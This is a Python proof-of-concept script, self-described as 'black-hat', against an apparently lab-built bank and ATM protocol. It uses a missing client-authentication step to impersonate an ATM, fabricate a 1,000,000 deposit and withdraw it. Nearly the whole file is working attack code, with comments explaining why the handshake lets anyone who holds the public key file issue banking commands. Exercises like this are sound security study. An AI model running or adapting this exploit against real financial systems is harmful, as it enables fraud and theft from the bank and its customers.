# Black-hat PoC- the bank never authenticates to the client
#
# The handshake authenticates the bank to ATM, but nothing authenticates the ATM to the bank. Any party holding
# bank_public.json can complete the handshake and issue banking commands. 
# Theres no PINs or client credentials of any kind.
#
# This impersonates a legitimate ATM, phantom money in, real cash out.
#
# Drop this in the same folder as the target's bank.py / atm.py / handshake.py.
# 
# start the bank (bank.py), then: (fake_atm.py)

import os

from atm import load_public, money_message
from handshake import connect, handshake_client, recv_app, send_app, HOST, PORT


def transact(sock, session, message):
    send_app(sock, session, message)
    return recv_app(sock, session)


def main():
    state_dir = os.path.dirname(os.path.abspath(__file__))
    # the "pinned" bank key file is public: any local user can read it, so an
    # attacker has everything needed to look like a real ATM.
    public = load_public(os.path.join(state_dir, "bank_public.json"))

    sock = connect(HOST, PORT)
    with sock:
        # the bank authenticates to us; we send it nothing proving who we are.
        session = handshake_client(
            sock, public["sign_pub"], public["enc_pub"],
            public["rsa_n"], public["rsa_e"],
        )
        print("\n -impersonating a legitimate ATM-")

        r = transact(sock, session, {"op": "balance"})
        print("balance before:", r["balance"])

        # deposit: no cash was inserted; the bank credits it anyway.
        r = transact(sock, session, money_message("deposit", 1_000_000, public))
        print("fabricated deposit of 1,000,000 accepted ->", r["status"], r["balance"])

        # withdraw: real money out against a deposit that never happened.
        r = transact(sock, session, money_message("withdraw", 1_000_000, public))
        print("withdrew 1,000,000 ->", r["status"], r["balance"])

        r = transact(sock, session, {"op": "balance"})
        print("balance after:", r["balance"])


if __name__ == "__main__":
    main()
